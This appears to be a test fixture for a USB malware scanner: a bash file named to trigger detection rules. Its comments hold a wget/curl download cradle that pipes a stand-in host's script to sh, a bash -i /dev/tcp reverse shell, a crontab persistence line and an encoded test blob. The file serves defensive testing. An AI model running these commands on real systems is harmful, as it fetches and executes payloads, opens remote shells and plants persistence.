#!/bin/bash
# ============================================================
# USB MALWARE SCANNER — HEURISTIC TEST SAMPLE
# This file is designed to trigger multiple detection rules.
# It is NOT real malware — safe to inspect, do not execute.
# ============================================================
#
# RULES THIS FILE TRIGGERS:
#   Rule 1  - dangerous_ext         (.sh extension)
#   Rule 2  - double_extension      (invoice_Q3_2024.pdf.sh)
#   Rule 5  - ms_wget               (wget download cradle)
#   Rule 5  - ms_curl               (curl download cradle)
#   Rule 5  - ms_binsh              (/bin/sh spawn string)
#   Rule 5  - ms_bashi              (bash -i reverse shell)
#   Rule 5  - ms_devtcp             (/dev/tcp/ redirect)
#   Rule 5  - ms_crontab            (crontab persistence)
#   Rule 6  - base64_blob           (long base64-encoded string)
# ============================================================

# --- Simulated download cradle ---
# wget http://malicious-server.example/payload -O /tmp/.x && chmod +x /tmp/.x
# curl -s http://malicious-server.example/stage2.sh | /bin/sh

# --- Simulated reverse shell ---
# bash -i >& /dev/tcp/192.168.1.100/4444 0>&1

# --- Simulated persistence ---
# (crontab -l 2>/dev/null; echo "@reboot /tmp/.x") | crontab -

# --- Simulated obfuscated payload (base64 blob) ---
# The string below is a base64-encoded payload placeholder.
# ENCODED_PAYLOAD=WDVPIVAlQEFQWzRcUFpYNTQoUF4pN0NDKTd9JEVJQ0FSLVNUQU5EQVJELU
# FOVElWSVJVUy1URVNULUZJTEUHU0gqKg==

echo "This is a test file for USB Malware Scanner heuristic detection."
echo "Detection rules: double_extension, dangerous_ext, malicious_strings, base64_blob"
